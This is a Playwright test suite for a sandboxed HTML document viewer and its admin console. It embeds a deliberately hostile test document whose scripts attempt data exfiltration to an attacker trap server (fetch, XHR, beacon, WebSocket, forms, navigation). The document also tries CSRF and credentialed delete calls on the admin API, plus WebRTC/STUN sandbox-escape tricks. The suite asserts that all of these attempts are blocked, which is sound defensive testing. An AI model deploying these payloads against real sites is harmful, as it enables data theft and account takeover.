import dgram from 'node:dgram';
import http from 'node:http';
import os from 'node:os';
import { expect, test } from '@playwright/test';
import {
  ADMIN_ORIGIN,
  VIEWER_ORIGIN,
  loginOwnerContext,
  writeDocument,
} from './helpers.js';

interface TrappedRequest {
  method: string;
  url: string;
  headers: http.IncomingHttpHeaders;
}

async function startAttackerTrapServer(): Promise<{
  origin: string;
  wsOrigin: string;
  received: TrappedRequest[];
  close: () => Promise<void>;
}> {
  const received: TrappedRequest[] = [];
  const server = http.createServer((req, res) => {
    received.push({
      method: req.method ?? 'UNKNOWN',
      url: req.url ?? '',
      headers: req.headers,
    });
    res.writeHead(200, { 'content-type': 'text/plain', 'access-control-allow-origin': '*' });
    res.end('EXFILTRATED');
  });
  server.on('upgrade', (req, socket) => {
    received.push({
      method: 'UPGRADE',
      url: req.url ?? '',
      headers: req.headers,
    });
    socket.destroy();
  });

  await new Promise<void>((resolve) => {
    server.listen(0, '127.0.0.1', () => resolve());
  });
  const addr = server.address();
  if (!addr || typeof addr === 'string') throw new Error('Failed to bind attacker trap server');
  const port = addr.port;
  return {
    // Use 127.0.0.1 so both Chromium and WebKit can reliably reach the trap server without DNS quirks,
    // while remaining strictly cross-origin from both admin.localhost and viewer.localhost.
    origin: `http://127.0.0.1:${port}`,
    wsOrigin: `ws://127.0.0.1:${port}`,
    received,
    close: () => new Promise<void>((resolve) => server.close(() => resolve())),
  };
}

/** Records any UDP datagram (e.g. a STUN binding request) on a LAN address the browser can reach. */
async function startUdpTrap(): Promise<{ host: string; port: number; received: number[]; close: () => Promise<void> } | null> {
  const host = Object.values(os.networkInterfaces()).flat()
    .find((iface) => iface && iface.family === 'IPv4' && !iface.internal)?.address;
  if (!host) return null;
  const socket = dgram.createSocket('udp4');
  const received: number[] = [];
  socket.on('message', (msg) => received.push(msg.length));
  await new Promise<void>((resolve) => socket.bind(0, '0.0.0.0', resolve));
  return {
    host,
    port: socket.address().port,
    received,
    close: () => new Promise<void>((resolve) => socket.close(() => resolve())),
  };
}

/** Tries to reach a STUN server through every realm a document script could obtain. */
function webrtcProbeScript(stunUrl: string): string {
  return `
    const log = [];
    const attempt = (label, Ctor) => {
      try {
        if (typeof Ctor !== 'function') { log.push('blocked:' + label); return; }
        const pc = new Ctor({ iceServers: [{ urls: '${stunUrl}' }] });
        pc.createDataChannel('x');
        pc.createOffer().then((o) => pc.setLocalDescription(o)).catch(() => {});
        log.push('created:' + label);
      } catch (e) { log.push('blocked:' + label); }
    };
    // Captured by a script placed before <head>, which the guard must still precede.
    attempt('pre-head', window.earlyRtc);
    attempt('direct', window.RTCPeerConnection);
    attempt('bracket', window['RTC' + 'PeerConnection']);
    try {
      const f = document.createElement('ifr' + 'ame');
      document.body.appendChild(f);
      attempt('child-realm', window[0] && window[0]['RTC' + 'PeerConnection']);
    } catch (e) { log.push('blocked:child-realm'); }
    try {
      const holder = document.createElement('div');
      holder.innerHTML = '<ifr' + 'ame srcdoc="<script>try{const p=new RTCPeerConnection({iceServers:[{urls:\\'${stunUrl}\\'}]});'
        + 'p.createDataChannel(\\'x\\');p.createOffer().then(o=>p.setLocalDescription(o))}catch(e){}</scr' + 'ipt>"></ifr' + 'ame>';
      document.body.appendChild(holder);
      log.push('attempted:srcdoc-child');
    } catch (e) { log.push('blocked:srcdoc-child'); }
    const childFrame = '<ifr' + 'ame srcdoc="<script>try{const p=new RTCPeerConnection({iceServers:[{urls:\\'${stunUrl}\\'}]});'
      + 'p.createDataChannel(\\'x\\');p.createOffer().then(o=>p.setLocalDescription(o))}catch(e){}</scr' + 'ipt>"></ifr' + 'ame>';
    try {
      const host = document.createElement('div');
      document.body.appendChild(host);
      host.attachShadow({ mode: 'closed' }).innerHTML = childFrame;
      log.push('attempted:shadow-child');
    } catch (e) { log.push('blocked:shadow-child'); }
    try {
      const host = document.createElement('div');
      document.body.appendChild(host);
      host.setHTMLUnsafe('<div><template shadowrootmode="closed">' + childFrame + '</template></div>');
      log.push('attempted:declarative-shadow-child');
    } catch (e) { log.push('blocked:declarative-shadow-child'); }
    try {
      // Tamper with DOM prototypes before inserting a nested iframe; the guard must still remove it.
      Element.prototype.remove = () => {};
      Element.prototype.matches = () => false;
      Element.prototype.querySelectorAll = () => [];
      NodeList.prototype.forEach = () => {};
      Array.prototype.forEach = () => {};
      Object.defineProperty(NodeList.prototype, 'length', { get: () => 0 });
      Object.defineProperty(MutationRecord.prototype, 'addedNodes', { get: () => [] });
      Function.prototype.apply = () => {};
      const holder = document.createElement('div');
      holder.innerHTML = childFrame;
      document.body.appendChild(holder);
      log.push('attempted:proto-tampered-child');
    } catch (e) { log.push('blocked:proto-tampered-child'); }
    try { document.write(childFrame); log.push('attempted:write'); } catch (e) { log.push('blocked:write'); }
    document.getElementById('webrtc-log').textContent = log.join(',');
  `;
}

function buildInteractiveAndHostileDoc(options: {
  title: string;
  attackerOrigin: string;
  attackerWsOrigin: string;
  adminOrigin: string;
  targetDocId: string;
  targetDocTitle: string;
}): string {
  return `<!doctype html>
<html lang="ja" data-brief="light">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1, viewport-fit=cover">
<meta name="robots" content="noindex, nofollow">
<base href="${options.attackerOrigin}/exfil-base/" target="_top">
<meta http-equiv="refresh" content="0;url=${options.attackerOrigin}/exfil-meta-refresh?d=secret">
<link rel="stylesheet" href="${options.attackerOrigin}/exfil-css?d=secret">
<link rel="prefetch" href="${options.attackerOrigin}/exfil-prefetch?d=secret">
<title>${options.title}</title>
<style>
  body { font-family: sans-serif; padding: 80px 20px 40px; background: #f1fafc; color: #0d1b24; }
  .bg-leak { background-image: url("${options.attackerOrigin}/exfil-css-bg?d=secret"); width: 10px; height: 10px; }
  .calc-box { background: #fff; padding: 16px; border-radius: 12px; margin-bottom: 16px; }
  .toc-spacer { height: 1800px; }
</style>
</head>
<body>
  <h1 id="doc-heading">${options.title}</h1>
  <div class="bg-leak"></div>
  <img src="${options.attackerOrigin}/exfil-img-tag.gif?d=secret" alt="trap">
  <script src="${options.attackerOrigin}/exfil-external-script.js?d=secret"></script>

  <section class="calc-box">
    <h2>クラウドコスト試算</h2>
    <label>単価 <input id="unit-price" type="number" value="1000"></label>
    <label>件数 <input id="qty" type="number" value="3"></label>
    <p>合計: <output id="total-result">3000</output> 円</p>
    <button id="chart-monthly" type="button">月次グラフ</button>
    <button id="chart-quarterly" type="button">四半期グラフ</button>
    <div id="chart-mode">月次</div>
    <svg id="chart-svg" viewBox="0 0 200 60" width="200" height="60">
      <rect id="bar-1" x="10" y="10" width="60" height="20" fill="#0284c7"></rect>
    </svg>
  </section>

  <form id="exfil-form" action="${options.attackerOrigin}/exfil-form-post" method="POST">
    <input type="hidden" name="secret" value="topsecret">
  </form>
  <form id="admin-csrf-form" action="${options.adminOrigin}/api/owner/documents/${options.targetDocId}/move" method="POST">
    <input type="hidden" name="projectName" value="乗っ取り先">
  </form>

  <a id="attack-link" href="${options.attackerOrigin}/exfil-link-click?d=secret">悪意のあるリンク</a>
  <button id="trigger-self-nav" type="button">画面遷移テスト</button>
  <a id="toc-anchor" href="#section-end">ページ内移動</a>

  <div id="probe-status">running</div>
  <pre id="probe-log"></pre>

  <div class="toc-spacer" aria-hidden="true"></div>
  <section id="section-end"><h2>末尾セクション</h2></section>
  <div class="toc-spacer" aria-hidden="true"></div>

  <script>
    // 1. Legitimate interactive calculation & chart switching MUST work.
    const priceEl = document.getElementById('unit-price');
    const qtyEl = document.getElementById('qty');
    const totalEl = document.getElementById('total-result');
    function recalc() {
      const total = Number(priceEl.value || 0) * Number(qtyEl.value || 0);
      totalEl.textContent = String(total);
    }
    priceEl.addEventListener('input', recalc);
    qtyEl.addEventListener('input', recalc);
    recalc();

    document.getElementById('chart-quarterly').addEventListener('click', () => {
      document.getElementById('chart-mode').textContent = '四半期';
      document.getElementById('bar-1').setAttribute('width', '140');
    });
    document.getElementById('chart-monthly').addEventListener('click', () => {
      document.getElementById('chart-mode').textContent = '月次';
      document.getElementById('bar-1').setAttribute('width', '60');
    });

    // 2. Hostile exfiltration & admin takeover probes (ALL must fail silently/with error and zero outbound traffic).
    const log = [];
    (async () => {
      // Dynamic image exfiltration
      try {
        const img = new Image();
        img.src = '${options.attackerOrigin}/exfil-img-js.gif?d=secret';
      } catch (e) { log.push('img-err'); }

      // fetch external
      try {
        const r = await fetch('${options.attackerOrigin}/exfil-fetch?d=secret');
        log.push('BAD:fetch-external:' + r.status);
      } catch (e) { log.push('blocked:fetch-external'); }

      // XHR external
      await new Promise((resolve) => {
        try {
          const xhr = new XMLHttpRequest();
          xhr.open('GET', '${options.attackerOrigin}/exfil-xhr?d=secret');
          xhr.onload = () => { log.push('BAD:xhr:' + xhr.status); resolve(); };
          xhr.onerror = () => { log.push('blocked:xhr'); resolve(); };
          xhr.send();
        } catch (e) { log.push('blocked:xhr-throw'); resolve(); }
      });

      // sendBeacon
      try {
        navigator.sendBeacon('${options.attackerOrigin}/exfil-beacon', 'secret');
      } catch (e) { log.push('blocked:beacon'); }

      // WebSocket
      try {
        new WebSocket('${options.attackerWsOrigin}/exfil-ws');
      } catch (e) { log.push('blocked:ws'); }

      // Form submissions (external + admin)
      try { document.getElementById('exfil-form').submit(); } catch (e) { log.push('blocked:form-ext'); }
      try { document.getElementById('admin-csrf-form').submit(); } catch (e) { log.push('blocked:form-admin'); }

      // Popup / top navigation
      try { window.open('${options.attackerOrigin}/exfil-open?d=secret'); } catch (e) { log.push('blocked:open'); }
      try { window.top.location.href = '${options.attackerOrigin}/exfil-top-nav?d=secret'; } catch (e) { log.push('blocked:top-nav'); }

      // Parent DOM access
      try {
        const parentTitle = window.parent.document.title;
        log.push('BAD:parent-dom:' + parentTitle);
      } catch (e) { log.push('blocked:parent-dom'); }

      // Admin API read/mutate while owner is logged in
      try {
        const r = await fetch('${options.adminOrigin}/api/owner/documents', {
          credentials: 'include',
          headers: { 'x-my-library-client': 'console' },
        });
        log.push('BAD:admin-read:' + r.status);
      } catch (e) { log.push('blocked:admin-read'); }

      try {
        const r = await fetch('${options.adminOrigin}/api/owner/documents/${options.targetDocId}/state', {
          method: 'PATCH',
          credentials: 'include',
          headers: { 'content-type': 'application/json', 'x-my-library-client': 'console' },
          body: JSON.stringify({ isFavorite: true }),
        });
        log.push('BAD:admin-patch:' + r.status);
      } catch (e) { log.push('blocked:admin-patch'); }

      try {
        const r = await fetch('${options.adminOrigin}/api/owner/documents/${options.targetDocId}', {
          method: 'DELETE',
          credentials: 'include',
          headers: { 'content-type': 'application/json', 'x-my-library-client': 'console' },
          body: JSON.stringify({ confirmTitle: '${options.targetDocTitle}' }),
        });
        log.push('BAD:admin-delete:' + r.status);
      } catch (e) { log.push('blocked:admin-delete'); }

      document.getElementById('probe-log').textContent = log.join('\\n');
      document.getElementById('probe-status').textContent = 'done';
    })();

    // Self-navigation probe triggered via button click
    document.getElementById('trigger-self-nav').addEventListener('click', () => {
      try {
        window.location.href = '${options.attackerOrigin}/exfil-self-nav?d=secret';
      } catch (e) {
        // blocked
      }
    });
  </script>
</body>
</html>`;
}

test.describe('Viewer sandbox and interactive mode', () => {
  test('documents using network APIs require consent and stay isolated from HTTP endpoints and the admin API', async ({
    browser,
  }) => {
    const trap = await startAttackerTrapServer();
    try {
      const unique = Date.now().toString(36);
      const canaryTitle = `保護対象カナリア資料-${unique}`;
      const canaryDoc = await writeDocument('publish_html', {
        project: `隔離検証-${unique}`,
        title: canaryTitle,
        html: `<!doctype html><html lang="ja"><head><meta charset="utf-8"><title>${canaryTitle}</title></head><body><p>消えてはいけない資料</p></body></html>`,
      });

      const hostileHtml = buildInteractiveAndHostileDoc({
        title: `試算＆隔離検証資料-${unique}`,
        attackerOrigin: trap.origin,
        attackerWsOrigin: trap.wsOrigin,
        adminOrigin: ADMIN_ORIGIN,
        targetDocId: canaryDoc.document_id,
        targetDocTitle: canaryTitle,
      });
      const hostileDoc = await writeDocument('publish_html', {
        project: `隔離検証-${unique}`,
        title: `試算＆隔離検証資料-${unique}`,
        html: hostileHtml,
      });

      const context = await browser.newContext();
      // Owner is actively logged into BOTH admin and viewer origins.
      await loginOwnerContext(context);
      const page = await context.newPage();

      // Sanity-check that the attacker trap server is genuinely reachable from outside the sandbox,
      // then clear the log so any subsequent hit proves a real exfiltration leak.
      const sanityRes = await context.request.get(`${trap.origin}/sanity-ping`);
      expect(sanityRes.status()).toBe(200);
      expect(trap.received.length).toBe(1);
      trap.received.length = 0;

      // Visit admin first so admin session is live in this browser context.
      await page.goto(`${ADMIN_ORIGIN}/`);
      await expect(page.locator(`.row-wrap[data-doc-id="${canaryDoc.document_id}"]`)).toBeVisible();

      // Open the hostile interactive document in viewer.
      await page.goto(hostileDoc.url);
      const frame = page.frameLocator('#document-sandbox');

      const enableScripts = page.getByRole('button', { name: 'この資料を信頼して操作を有効にする' });
      const readButton = page.getByRole('button', { name: '既読にする' });
      await expect(page.locator('#document-sandbox')).toHaveAttribute('sandbox', '');
      await expect(frame.locator('#probe-status')).toHaveText('running');

      // When scripts are present, the read button stays at the top-right edge, the question button sits to its
      // left, and enable-scripts to the left of that.
      const viewportWidth = page.viewportSize()!.width;
      const homeBox = await page.locator('a.home-btn').boundingBox();
      const readBoxBefore = await readButton.boundingBox();
      const askBox = await page.locator('#ask-ai').boundingBox();
      const enableBox = await enableScripts.boundingBox();
      expect(Math.abs(viewportWidth - (readBoxBefore!.x + readBoxBefore!.width) - homeBox!.x)).toBeLessThanOrEqual(1);
      for (const box of [askBox!, enableBox!]) {
        expect(Math.abs(box.y + box.height / 2 - (readBoxBefore!.y + readBoxBefore!.height / 2))).toBeLessThanOrEqual(1);
      }
      expect(readBoxBefore!.x).toBeGreaterThan(askBox!.x + askBox!.width);
      expect(readBoxBefore!.x - (askBox!.x + askBox!.width)).toBeLessThanOrEqual(16);
      expect(askBox!.x).toBeGreaterThan(enableBox!.x + enableBox!.width);
      expect(askBox!.x - (enableBox!.x + enableBox!.width)).toBeLessThanOrEqual(16);

      // In-page TOC anchor works even before enabling scripts (sandbox=""), without leaking or erroring.
      await frame.locator('#toc-anchor').click();
      await expect.poll(async () => frame.locator('#section-end').evaluate((el) => ({
        inView: window.scrollY > 500 && Math.abs(el.getBoundingClientRect().top) <= 4,
        hash: window.location.hash,
      }))).toEqual({ inView: true, hash: '#section-end' });

      await enableScripts.click();
      await expect(page.locator('#document-sandbox')).toHaveAttribute('sandbox', 'allow-scripts');
      await expect(enableScripts).toHaveCount(0);
      const readBoxAfter = await readButton.boundingBox();
      expect(Math.abs(readBoxAfter!.x - readBoxBefore!.x)).toBeLessThanOrEqual(1);

      // 1. Interactive calculation JS works!
      await expect(frame.locator('#total-result')).toHaveText('3000');
      await frame.locator('#unit-price').fill('2500');
      await frame.locator('#qty').fill('4');
      await expect(frame.locator('#total-result')).toHaveText('10000');

      // Chart switching JS works!
      await expect(frame.locator('#chart-mode')).toHaveText('月次');
      await frame.locator('#chart-quarterly').click();
      await expect(frame.locator('#chart-mode')).toHaveText('四半期');
      await expect(frame.locator('#bar-1')).toHaveAttribute('width', '140');

      // Wait for all embedded hostile probes to complete.
      await expect(frame.locator('#probe-status')).toHaveText('done');
      const probeLog = await frame.locator('#probe-log').textContent();
      expect(probeLog).not.toContain('BAD:');

      // In-page TOC anchor continues to work after enabling scripts (sandbox="allow-scripts").
      await frame.locator('#toc-anchor').click();
      await expect.poll(async () => frame.locator('#section-end').evaluate((el) => ({
        inView: window.scrollY > 500 && Math.abs(el.getBoundingClientRect().top) <= 4,
        hash: window.location.hash,
      }))).toEqual({ inView: true, hash: '#section-end' });

      // Trigger JS self-navigation (window.location.href = attacker), then reload and trigger
      // external link click separately, because Chromium replaces the iframe with a CSP error
      // document as soon as the first blocked navigation attempt fires.
      await frame.locator('#trigger-self-nav').evaluate((el: HTMLElement) => el.click(), { timeout: 3000 }).catch(() => {});
      await page.waitForTimeout(400);

      // Consent is per view: the reload starts with scripts disabled again.
      await page.reload();
      await expect(page.locator('#document-sandbox')).toHaveAttribute('sandbox', '');
      await enableScripts.click();
      await expect(frame.locator('#attack-link')).toBeVisible();
      await frame.locator('#attack-link').evaluate((el: HTMLElement) => el.click(), { timeout: 3000 }).catch(() => {});
      await page.waitForTimeout(400);

      // 2. ZERO requests reached the external attacker server across ALL vectors!
      expect(
        trap.received,
        `Unexpected outbound requests leaked to attacker server: ${JSON.stringify(trap.received)}`,
      ).toEqual([]);

      // 3. Still on the viewer page (no top-level hijacking).
      expect(page.url()).toBe(hostileDoc.url);

      // 4. Canary document in admin API was neither deleted nor modified (isFavorite stayed false).
      const ownerRes = await context.request.get(`${ADMIN_ORIGIN}/api/owner/documents`, {
        headers: { 'x-my-library-client': 'console' },
      });
      expect(ownerRes.status()).toBe(200);
      const list = await ownerRes.json();
      const canaryAfter = list.documents.find((d: { id: string }) => d.id === canaryDoc.document_id);
      expect(canaryAfter).toBeTruthy();
      expect(canaryAfter.isFavorite).toBe(false);
      expect(canaryAfter.projectName).toBe(`隔離検証-${unique}`);

      await context.close();
    } finally {
      await trap.close();
    }
  });

  test('ordinary interactive and script-free documents run scripts automatically', async ({ browser }) => {
    const unique = Date.now().toString(36);
    const interactive = await writeDocument('publish_html', {
      project: `自動実行検証-${unique}`,
      title: `自動実行検証-${unique}`,
      html: '<!doctype html><html lang="ja"><head><meta charset="utf-8"><title>自動実行</title></head>'
        + `<body><p id="state">idle</p><img id="viewer-icon-probe" src="${VIEWER_ORIGIN}/icons/favicon-32.png" alt="">`
        + '<script>document.getElementById(\'state\').textContent = \'ran\';</script></body></html>',
    });
    const plain = await writeDocument('publish_html', {
      project: `自動実行検証-${unique}`,
      title: `スクリプトなし-${unique}`,
      html: '<!doctype html><html lang="ja"><head><meta charset="utf-8"><title>本文のみ</title></head>'
        + '<body><p>fetch や WebSocket を解説する本文</p></body></html>',
    });

    const context = await browser.newContext();
    await loginOwnerContext(context);
    const page = await context.newPage();
    const enableScripts = page.getByRole('button', { name: 'この資料を信頼して操作を有効にする' });

    await page.goto(interactive.url);
    await expect(page.locator('#document-sandbox')).toHaveAttribute('sandbox', 'allow-scripts');
    await expect(page.frameLocator('#document-sandbox').locator('#state')).toHaveText('ran');
    // Even though the viewer shell permits img-src 'self' for favicons, the sandboxed document's
    // inner meta CSP still blocks images from the viewer origin.
    await expect.poll(() =>
      page.frameLocator('#document-sandbox').locator('#viewer-icon-probe').evaluate((el: HTMLImageElement) => ({
        complete: el.complete,
        naturalWidth: el.naturalWidth,
      })),
    ).toEqual({ complete: true, naturalWidth: 0 });
    await expect(enableScripts).toHaveCount(0);

    // Script-free documents also run, so the injected mobile helpers work everywhere.
    await page.goto(plain.url);
    await expect(page.locator('#document-sandbox')).toHaveAttribute('sandbox', 'allow-scripts');
    await expect(enableScripts).toHaveCount(0);

    await context.close();
  });

  test('WebRTC cannot reach a STUN server from an interactive document', async ({ browser }) => {
    const trap = await startUdpTrap();
    test.skip(!trap, 'no non-loopback IPv4 address to receive STUN traffic');
    try {
      const stunUrl = `stun:${trap!.host}:${trap!.port}`;
      const context = await browser.newContext();
      await loginOwnerContext(context);
      const page = await context.newPage();

      // Positive control: outside the viewer this engine really sends STUN to the trap.
      await page.goto(`${ADMIN_ORIGIN}/`);
      const controlCreated = await page.evaluate((url) => {
        if (typeof RTCPeerConnection !== 'function') return false;
        const pc = new RTCPeerConnection({ iceServers: [{ urls: url }] });
        pc.createDataChannel('x');
        void pc.createOffer().then((o) => pc.setLocalDescription(o));
        return true;
      }, stunUrl);
      test.skip(!controlCreated, 'this browser engine has no RTCPeerConnection');
      await expect.poll(() => trap!.received.length, { timeout: 5000 }).toBeGreaterThan(0).catch(() => {});
      test.skip(trap!.received.length === 0, 'this browser engine does not send STUN to the trap even outside the sandbox');
      await page.close();
      trap!.received.length = 0;

      const unique = Date.now().toString(36);
      const doc = await writeDocument('publish_html', {
        project: `WebRTC検証-${unique}`,
        title: `WebRTC検証-${unique}`,
        html: `<!doctype html><script>var earlyRtc = this['R' + 'TCPeerConnection'];</script>`
          + `<html lang="ja"><head><meta charset="utf-8"><title>WebRTC検証</title></head>`
          + `<body><p id="webrtc-log">pending</p>`
          + `<div><template shadowrootmode="closed"><iframe srcdoc="<script>try{const p=new RTCPeerConnection({iceServers:[{urls:'${stunUrl}'}]});p.createDataChannel('x');p.createOffer().then(o=>p.setLocalDescription(o))}catch(e){}</script>"></iframe></template></div>`
          + `<script>${webrtcProbeScript(stunUrl)}</script></body></html>`,
      });
      const viewer = await context.newPage();
      await viewer.goto(doc.url);
      await expect(viewer.locator('#document-sandbox')).toHaveAttribute('sandbox', '');
      await viewer.getByRole('button', { name: 'この資料を信頼して操作を有効にする' }).click();
      const log = viewer.frameLocator('#document-sandbox').locator('#webrtc-log');
      await expect(log).not.toHaveText('pending');
      await viewer.waitForTimeout(3000);

      expect(
        trap!.received,
        `STUN traffic leaked from the sandbox (probe log: ${await log.textContent()})`,
      ).toEqual([]);
      await context.close();
    } finally {
      await trap?.close();
    }
  });

  test('article table-of-contents links jump to target sections in interactive documents', async ({
    browser,
  }) => {
    const unique = Date.now().toString(36);
    const html = `<!doctype html>
<html lang="ja" data-brief="light">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1, viewport-fit=cover">
<title>目次遷移テスト-${unique}</title>
<style>
  body { margin: 0; font-family: sans-serif; }
  .wrap { max-width: 800px; margin: 0 auto; padding: 80px 20px 20px; }
  .toc a { display: inline-block; padding: 6px 0; }
  section { padding: 48px 0; min-height: 1400px; }
</style>
<script>document.documentElement.dataset.ready = '1';</script>
</head>
<body>
<div class="wrap">
  <nav class="toc" aria-label="目次">
    <h2>目次</h2>
    <ol>
      <li><a href="#s1"><span class="num">01</span>第1節</a></li>
      <li><a href="#s2"><span class="num">02</span>第2節</a></li>
      <li><a href="#まとめ"><span class="num">03</span>まとめ</a></li>
    </ol>
  </nav>
  <section id="s1"><h2>第1節</h2><p>本文1</p></section>
  <section id="s2"><h2>第2節</h2><p>本文2</p><a id="back-to-top" href="#">先頭へ</a></section>
  <section id="まとめ"><h2>まとめ</h2><p>本文3</p></section>
</div>
</body>
</html>`;

    const doc = await writeDocument('publish_html', {
      project: `目次検証-${unique}`,
      title: `目次遷移テスト-${unique}`,
      html,
    });

    const context = await browser.newContext();
    await loginOwnerContext(context);
    const page = await context.newPage();
    await page.goto(doc.url);

    const frame = page.frameLocator('#document-sandbox');
    const expectSectionInView = async (id: string) => {
      await expect.poll(async () => frame.locator(`[id="${id}"]`).evaluate((el) => (
        window.scrollY > 500 && Math.abs(el.getBoundingClientRect().top) <= 4
      ))).toBe(true);
    };

    // Ordinary documents start interactive (sandbox="allow-scripts"); the disabled mode is covered above.
    await expect(page.locator('#document-sandbox')).toHaveAttribute('sandbox', 'allow-scripts');
    await frame.locator('.toc a[href="#s2"]').click();
    await expectSectionInView('s2');

    // Return to top via empty fragment `#`, then jump to a Japanese ID anchor
    await frame.locator('#back-to-top').click();
    await expect.poll(() => frame.locator('body').evaluate(() => window.scrollY)).toBeLessThanOrEqual(4);
    await frame.locator('.toc a[href="#まとめ"]').click();
    await expectSectionInView('まとめ');
    expect(page.url()).toBe(doc.url);
    await expect(page.getByRole('button', { name: 'この資料を信頼して操作を有効にする' })).toHaveCount(0);

    await context.close();
  });

  test('read button sits at the top right and only accepts same-origin posts', async ({ browser }) => {
    const unique = Date.now().toString(36);
    const title = `既読ボタン検証-${unique}`;
    const doc = await writeDocument('publish_html', {
      project: `既読検証-${unique}`,
      title,
      html: `<!doctype html><html lang="ja"><head><meta charset="utf-8"><title>${title}</title></head>`
        + `<body><h1>${title}</h1><div style="height:2400px">長い本文</div><p id="last">最後の段落</p></body></html>`,
    });
    const documentId = doc.document_id;
    const readUrl = doc.url.replace(/\/d\/([^/]+)$/, '/d/$1/read');

    const context = await browser.newContext();
    await loginOwnerContext(context);
    const page = await context.newPage();
    await page.goto(doc.url);

    // A document without scripts gets no "enable scripts" control.
    await expect(page.getByRole('button', { name: 'この資料を信頼して操作を有効にする' })).toHaveCount(0);

    // The read button sits at the top-right edge, aligned vertically with the home button, visible without scrolling.
    const readButton = page.getByRole('button', { name: '既読にする' });
    await expect(readButton).toBeInViewport();
    const viewportWidth = page.viewportSize()!.width;
    const homeBox = await page.locator('a.home-btn').boundingBox();
    const readBox = await readButton.boundingBox();
    expect(Math.abs(readBox!.y + readBox!.height / 2 - (homeBox!.y + homeBox!.height / 2))).toBeLessThanOrEqual(1);
    expect(Math.abs(viewportWidth - (readBox!.x + readBox!.width) - homeBox!.x)).toBeLessThanOrEqual(1);
    expect(readBox!.x).toBeGreaterThan(viewportWidth / 2);
    // Icon only, same size as the home button.
    await expect(readButton).toHaveText('');
    expect(Math.abs(readBox!.width - homeBox!.width)).toBeLessThanOrEqual(1);

    // Cross-site and origin-less posts cannot change read state.
    const foreign = await context.request.post(readUrl, {
      form: { updated_at: new Date().toISOString() },
      headers: { origin: 'http://attacker.localhost:9999' },
    });
    expect(foreign.status()).toBe(403);
    const originless = await context.request.post(readUrl, { form: { updated_at: new Date().toISOString() } });
    expect(originless.status()).toBe(403);

    await readButton.click();
    await page.waitForURL(`${ADMIN_ORIGIN}/`);
    await expect(page.locator(`.row-wrap[data-doc-id="${documentId}"] .dot.read`).first()).toBeVisible();

    await context.close();
  });
  test('home screen app opens documents on the console origin with the same isolation', async ({ browser }) => {
    const unique = Date.now().toString(36);
    const title = `ホーム画面起動-${unique}`;
    const doc = await writeDocument('publish_html', {
      project: `ホーム画面-${unique}`,
      title,
      html: `<!doctype html><html lang="ja"><head><meta charset="utf-8"><title>${title}</title></head>`
        + `<body><h1>${title}</h1><p id="out">running</p><script>`
        + `let cookie = ''; try { cookie = document.cookie; } catch (e) {}`
        + `document.getElementById('out').textContent = window.origin === 'null' && !cookie ? 'isolated' : 'leaked';`
        + `</script></body></html>`,
    });
    const documentId = doc.document_id;
    const shellUrl = `${ADMIN_ORIGIN}/d/${documentId}`;

    const context = await browser.newContext();
    await loginOwnerContext(context);
    // iOS Safari reports a home screen launch through navigator.standalone.
    await context.addInitScript(() => Object.defineProperty(Navigator.prototype, 'standalone', { get: () => true }));
    const page = await context.newPage();
    await page.goto(ADMIN_ORIGIN);
    const row = page.locator('.row-wrap').filter({ hasText: title });
    await expect(row.locator('a.row')).toHaveAttribute('href', `/d/${documentId}`);

    const [response] = await Promise.all([
      page.waitForResponse((res) => res.url().split('?')[0] === shellUrl),
      row.locator('a.row').click(),
    ]);
    // theme-toggle.js removes the carried ?theme= from the address once the shell has loaded.
    await page.waitForURL(shellUrl);
    const csp = response.headers()['content-security-policy'];
    expect(csp).toContain("connect-src 'none'");
    expect(csp).toContain("frame-ancestors 'none'");
    const sandbox = page.locator('#document-sandbox');
    await expect(sandbox).toHaveAttribute('sandbox', 'allow-scripts');
    // The document runs in an opaque origin: no access to the console's cookies or storage.
    await expect(page.frameLocator('#document-sandbox').locator('#out')).toHaveText('isolated');

    // The read form only accepts same-origin posts on the console origin, too.
    const foreign = await context.request.post(`${shellUrl}/read`, {
      form: { updated_at: new Date().toISOString() },
      headers: { origin: VIEWER_ORIGIN },
    });
    expect(foreign.status()).toBe(403);

    await page.getByRole('button', { name: '既読にする' }).click();
    await page.waitForURL(`${ADMIN_ORIGIN}/`);
    await expect(page.locator(`.row-wrap[data-doc-id="${documentId}"] .dot.read`).first()).toBeVisible();

    await context.close();
  });

  test('viewer renders documents whose title contains legacy sentinel text and admin console enforces strict script-src', async ({
    browser,
  }) => {
    const unique = Date.now().toString(36);
    const title = `__MY_LIBRARY_SRCDOC__-${unique}`;
    const doc = await writeDocument('publish_html', {
      project: `センチネル検証-${unique}`,
      title,
      html: `<!doctype html><html lang="ja"><head><meta charset="utf-8"><title>${title}</title></head>`
        + `<body><h1 id="real-body">本文正常表示</h1></body></html>`,
    });

    const context = await browser.newContext();
    await loginOwnerContext(context);
    const page = await context.newPage();

    const cspErrors: string[] = [];
    page.on('console', (msg) => {
      if (msg.type() === 'error' && /content security policy/i.test(msg.text())) {
        cspErrors.push(msg.text());
      }
    });

    const adminRes = await page.goto(`${ADMIN_ORIGIN}/`);
    expect(adminRes?.headers()['content-security-policy']).toContain("script-src 'self'");
    expect(adminRes?.headers()['content-security-policy']).not.toContain("script-src 'self' 'unsafe-inline'");
    await expect(page.locator(`.row-wrap[data-doc-id="${doc.document_id}"]`)).toBeVisible();
    expect(cspErrors).toEqual([]);

    await page.goto(doc.url);
    await expect(page.frameLocator('#document-sandbox').locator('#real-body')).toHaveText('本文正常表示');

    await context.close();
  });
});
